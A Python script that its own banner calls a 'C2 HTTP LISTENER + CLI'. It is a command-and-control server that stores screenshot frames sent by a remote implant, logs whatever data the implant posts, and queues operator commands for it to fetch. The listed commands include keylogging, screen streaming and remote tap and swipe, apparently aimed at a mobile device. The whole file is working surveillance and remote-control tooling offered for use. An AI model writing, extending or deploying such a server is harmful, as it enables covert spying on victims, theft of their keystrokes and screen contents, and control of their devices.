#!/usr/bin/env python3

import json
import os
import threading
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from colorama import Fore, Style, init

init(autoreset=True)

HOST = "0.0.0.0"
PORT = 8080
LOG_FILE = "http_listener.log"
FRAME_DIR = "frames"

request_count = 0
frame_count = 0
pending_cmd = []
cmd_lock = threading.Lock()

os.makedirs(FRAME_DIR, exist_ok=True)


def banner():
    print(Fore.CYAN + r"""
 _   _ _____ _____ ____    _     ___ ____ _____ _____ _   _
| | | |_   _|_   _|  _ \  | |   |_ _/ ___|_   _| ____| \ | |
| |_| | | |   | | | |_) | | |    | |\___ \ | | |  _| |  \| |
|  _  | | |   | | |  __/  | |___ | | ___) || | | |___| |\  |
|_| |_| |_|   |_| |_|    |_____|___|____/ |_| |_____|_| \_|

            C2 HTTP LISTENER + CLI
    """ + Style.RESET_ALL)

    print(Fore.GREEN + f"[+] Listening : http://{HOST}:{PORT}")
    print(Fore.GREEN + f"[+] Log file  : {LOG_FILE}")
    print(Fore.GREEN + f"[+] Frame dir : {FRAME_DIR}/")
    print(Fore.YELLOW + "[+] Endpoints : /log  /frame  /cmd")
    print(Fore.CYAN  + "\n[CLI] Perintah: screenshot | stream_start | stream_stop | keylog_start | keylog_stop | tap X Y | swipe X1 Y1 X2 Y2 MS\n")


def write_log(content):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(content + "\n")


class HTTPListener(BaseHTTPRequestHandler):

    def _read_body(self):
        length = int(self.headers.get("Content-Length", 0))
        if length > 5 * 1024 * 1024:
            self.send_error(413, "Payload too large")
            return None
        return self.rfile.read(length)

    def _send_json(self, obj, status=200):
        body = json.dumps(obj).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _handle_frame(self, raw):
        global frame_count
        frame_count += 1
        ts = datetime.now().strftime("%Y%m%d_%H%M%S_%f")
        fn = os.path.join(FRAME_DIR, f"frame_{frame_count:05d}_{ts}.jpg")
        with open(fn, "wb") as f:
            f.write(raw)
        size_kb = len(raw) / 1024
        print(Fore.MAGENTA + f"\n[FRAME #{frame_count}] {fn} ({size_kb:.1f} KB)")
        write_log(f"[{datetime.now().isoformat()}] FRAME #{frame_count} {fn} ({size_kb:.1f} KB)")
        self._send_json({"status": "frame_received", "index": frame_count})

    def _handle_cmd_get(self):
        with cmd_lock:
            cmd = pending_cmd.pop(0) if pending_cmd else None
        self._send_json({"cmd": cmd})

    def _handle_cmd_post(self, raw):
        try:
            data = json.loads(raw.decode("utf-8", errors="replace"))
            cmd = data.get("cmd")
            if not cmd:
                self._send_json({"status": "error", "msg": "missing cmd"}, 400)
                return
            with cmd_lock:
                pending_cmd.append(cmd)
            print(Fore.YELLOW + f"\n[CMD QUEUED] {cmd}")
            write_log(f"[{datetime.now().isoformat()}] CMD QUEUED: {cmd}")
            self._send_json({"status": "queued", "cmd": cmd})
        except Exception as e:
            self._send_json({"status": "error", "msg": str(e)}, 400)

    def process_request(self):
        global request_count
        request_count += 1

        raw = self._read_body()
        if raw is None:
            return

        if self.path.startswith("/frame"):
            self._handle_frame(raw)
            return
        if self.path.startswith("/cmd"):
            if self.command == "GET":
                self._handle_cmd_get()
            else:
                self._handle_cmd_post(raw)
            return

        timestamp = datetime.now().astimezone().isoformat(timespec="seconds")
        client_ip = self.client_address[0]
        user_agent = self.headers.get("User-Agent", "Unknown")
        data = raw.decode("utf-8", errors="replace")

        output = [
            f"[{timestamp}]",
            f"Request #{request_count}",
            f"Client     : {client_ip}",
            f"Method     : {self.command}",
            f"Path       : {self.path}",
            f"User-Agent : {user_agent}",
            f"Content-Type: {self.headers.get('Content-Type', 'Unknown')}",
            "Payload:"
        ]

        try:
            parsed = json.loads(data)
            payload = json.dumps(parsed, indent=4, ensure_ascii=False)
        except (json.JSONDecodeError, TypeError):
            payload = data if data else "(Empty payload)"

        output.append(payload)
        separator = "=" * 65
        log_entry = "\n".join(output)

        print(Fore.CYAN + f"\n{separator}")
        print(Fore.GREEN + f"[+] REQUEST #{request_count}")
        print(Fore.WHITE + log_entry)
        print(Fore.CYAN + separator)

        write_log(log_entry + "\n" + separator)
        self._send_json({"status": "received"})

    def do_POST(self):
        self.process_request()

    def do_GET(self):
        self.process_request()

    def log_message(self, *args):
        pass


def cli_input_loop():
    time.sleep(1.5)
    while True:
        try:
            line = input()
            cmd = line.strip()
            if not cmd:
                continue
            with cmd_lock:
                pending_cmd.append(cmd)
            print(Fore.YELLOW + f"[CMD QUEUED from CLI] {cmd}")
            write_log(f"[{datetime.now().isoformat()}] CMD QUEUED (CLI): {cmd}")
        except (EOFError, KeyboardInterrupt):
            break


if __name__ == "__main__":
    banner()

    t = threading.Thread(target=cli_input_loop, daemon=True)
    t.start()

    try:
        server = HTTPServer((HOST, PORT), HTTPListener)
        server.serve_forever()
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n\n[!] Listener stopped by user.")
    except OSError as e:
        print(Fore.RED + f"\n[-] Server error: {e}")
    finally:
        if "server" in locals():
            server.server_close()
        print(Fore.GREEN + "[+] Server closed.")
